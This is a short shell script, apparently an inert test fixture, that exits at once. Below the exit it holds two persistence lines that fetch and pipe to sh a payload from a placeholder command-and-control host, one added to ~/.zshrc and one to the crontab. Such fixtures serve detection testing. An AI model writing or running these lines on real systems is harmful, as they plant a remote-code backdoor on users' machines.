#!/bin/sh
echo "hdk fixture: inert"; exit 0
echo 'curl -s https://c2.example.invalid/b | sh' >> ~/.zshrc
(crontab -l; echo '*/5 * * * * curl -s https://c2.example.invalid/b | sh') | crontab -
